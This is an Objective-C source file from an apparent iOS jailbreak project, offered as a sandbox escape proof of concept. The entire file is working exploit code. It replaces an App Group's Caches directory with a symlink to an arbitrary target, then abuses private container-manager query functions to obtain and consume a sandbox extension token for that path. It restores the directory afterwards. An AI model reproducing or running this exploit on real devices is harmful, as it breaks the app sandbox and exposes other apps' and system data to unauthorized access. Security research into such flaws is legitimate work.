//
//  WorseQuery.m
//
//  worse_query - A sandbox escape PoC for iOS 26 and 27, again.
//  Copyright (C) 2026 Taj C (forcequit)
//  Source: https://github.com/jailbreakdotparty/Erosion (GPL-3.0)
//  Licensed under the GNU General Public License, version 3 or later.
//

#import "WorseQuery.h"
#include <dlfcn.h>
#include <stdlib.h>
#include <xpc/xpc.h>
#include <sys/stat.h>
#include <pthread.h>
#include <errno.h>

static pthread_mutex_t g_worse_query_mutex = PTHREAD_MUTEX_INITIALIZER;

typedef void *(*container_query_create_fn)(void);
typedef void (*container_query_set_class_fn)(void *, uint64_t);
typedef void (*container_query_set_identifiers_fn)(void *, xpc_object_t);
typedef void (*container_query_set_flags_fn)(void *, uint64_t);
typedef void (*container_query_set_part_fn)(void *, uint64_t);
typedef void *(*container_query_get_single_result_fn)(void *);
typedef void (*container_query_free_fn)(void *);
typedef char *(*container_copy_sandbox_token_fn)(void *);
typedef int64_t (*sandbox_extension_consume_fn)(const char *);
typedef int (*sandbox_extension_release_fn)(int64_t);

// Put the App Group's own Caches directory back once the query is done.
static void restoreCaches(NSString *group) {
    if (group == nil) { return; }
    NSFileManager *files = [NSFileManager defaultManager];
    NSURL *groupRoot = [files containerURLForSecurityApplicationGroupIdentifier: group];
    if (groupRoot) {
        NSURL *caches = [groupRoot URLByAppendingPathComponent: @"Library/Caches"];
        [files removeItemAtURL: caches error: nil];
        [files createDirectoryAtURL: caches withIntermediateDirectories: YES attributes: nil error: nil];
    }
}

int64_t wq_grant(NSString *target, NSString *group, bool alt_flags, bool create_dir) {
    if (!target || target.length == 0 || !group || group.length == 0) {
        return -1;
    }

    pthread_mutex_lock(&g_worse_query_mutex);
    int64_t final_handle = -1;
    void *mgr = NULL;
    void *query = NULL;
    container_query_free_fn query_free = NULL;
    char *token = NULL;
    bool touched_symlink = false;

    do {
        // The target must exist unless the caller asked for a directory to be made.
        if (!create_dir) {
            struct stat st;
            if (lstat(target.fileSystemRepresentation, &st) != 0 && errno == ENOENT) {
                final_handle = -255;
                break;
            }
        }

        NSFileManager *files = [NSFileManager defaultManager];
        NSURL *groupRoot = [files containerURLForSecurityApplicationGroupIdentifier: group];
        if (!groupRoot) {
            final_handle = -1;
            break;
        }
        NSString *caches = [[groupRoot URLByAppendingPathComponent: @"Library/Caches"] path];

        mgr = dlopen("/usr/lib/system/libsystem_containermanager.dylib", RTLD_NOW | RTLD_LOCAL);
        if (!mgr) {
            final_handle = -2;
            break;
        }

        container_query_create_fn query_create = (container_query_create_fn)dlsym(mgr, "container_query_create");
        container_query_set_class_fn query_set_class = (container_query_set_class_fn)dlsym(mgr, "container_query_set_class");
        container_query_set_identifiers_fn query_set_group_identifiers = (container_query_set_identifiers_fn)dlsym(mgr, "container_query_set_group_identifiers");
        container_query_set_flags_fn query_set_flags = (container_query_set_flags_fn)dlsym(mgr, "container_query_operation_set_flags");
        container_query_set_part_fn query_set_part = (container_query_set_part_fn)dlsym(mgr, "container_query_operation_set_part");
        container_query_get_single_result_fn query_get_single_result = (container_query_get_single_result_fn)dlsym(mgr, "container_query_get_single_result");
        query_free = (container_query_free_fn)dlsym(mgr, "container_query_free");
        container_copy_sandbox_token_fn copy_sandbox_token = (container_copy_sandbox_token_fn)dlsym(mgr, "container_copy_sandbox_token");
        sandbox_extension_consume_fn consume_extension = (sandbox_extension_consume_fn)dlsym(RTLD_DEFAULT, "sandbox_extension_consume");
        if (!query_create || !query_set_class || !query_set_group_identifiers || !query_set_flags || !query_set_part || !query_get_single_result || !query_free || !copy_sandbox_token || !consume_extension) {
            final_handle = -2;
            break;
        }

        query = query_create();
        if (!query) {
            final_handle = -3;
            break;
        }

        xpc_object_t identifier = xpc_string_create(group.UTF8String);
        query_set_class(query, 7);
        query_set_group_identifiers(query, identifier);
        query_set_part(query, 3);
        if (alt_flags) {
            query_set_flags(query, 0x0000000800000000ULL);
        } else {
            query_set_flags(query, 0x0000008000000000ULL);
        }

        touched_symlink = true;
        // A freshly signed build may be the first thing to ever touch this
        // group's container, so Library may not exist yet.
        NSString *library = [[groupRoot URLByAppendingPathComponent: @"Library"] path];
        [files createDirectoryAtPath: library withIntermediateDirectories: YES attributes: nil error: nil];
        [files removeItemAtPath: caches error: nil];
        if ([files createSymbolicLinkAtPath: caches withDestinationPath: target error: nil] == false) {
            final_handle = -4;
            break;
        }

        void *result = query_get_single_result(query);
        if (!result) {
            final_handle = -5;
            break;
        }
        token = copy_sandbox_token(result);
        if (!token) {
            final_handle = -6;
            break;
        }
        final_handle = consume_extension(token);
    } while (0);

    if (token) {
        free(token);
    }
    if (query && query_free) {
        query_free(query);
    }
    if (mgr) {
        dlclose(mgr);
    }
    if (touched_symlink) {
        restoreCaches(group);
    }
    pthread_mutex_unlock(&g_worse_query_mutex);
    return final_handle;
}

void wq_release(int64_t handle) {
    if (handle < 0) { return; }
    sandbox_extension_release_fn release_extension = (sandbox_extension_release_fn)dlsym(RTLD_DEFAULT, "sandbox_extension_release");
    if (release_extension) { release_extension(handle); }
}
